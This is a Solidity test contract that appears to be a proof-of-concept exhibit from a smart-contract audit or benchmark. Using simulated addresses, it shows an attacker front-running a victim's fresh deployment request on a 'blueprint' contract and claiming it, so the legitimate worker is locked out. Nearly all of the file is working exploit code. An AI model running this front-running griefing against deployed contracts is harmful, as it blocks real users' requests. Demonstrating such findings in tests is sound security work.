// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L10_r2 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant WORKER = address(0xCAFE);
    address internal constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Request A: legitimate worker claims it successfully (probe before).
        bytes32 pidA = bytes32(uint256(1001));
        vm.prank(VICTIM);
        bytes32 reqA = blueprint.createProjectIDAndDeploymentRequest(
            pidA, "base64ProposalA", "https://server.example"
        );

        bytes memory dataA = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pidA, reqA
        );
        vm.prank(WORKER);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), dataA);
        assertTrue(okBefore, "legit worker could not claim fresh request before attack");

        // Request B: victim creates a fresh zero-fee request with dummy worker.
        bytes32 pidB = bytes32(uint256(1002));
        vm.prank(VICTIM);
        bytes32 reqB = blueprint.createProjectIDAndDeploymentRequest(
            pidB, "base64ProposalB", "https://server.example"
        );

        // Attacker front-runs and claims the fresh request.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        (uint256 status, address assignedWorker) =
            blueprint.requestDeploymentStatus(reqB);
        assertEq(status, 2, "attacker did not claim request"); // Status.Pickup == 2
        assertEq(assignedWorker, ATTACKER, "attacker not assigned as worker");

        // Legit worker can no longer claim the fresh request (probe after).
        bytes memory dataB = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pidB, reqB
        );
        vm.prank(WORKER);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), dataB);
        assertFalse(okAfter, "legit worker still able to claim after attacker griefing");
    }
}

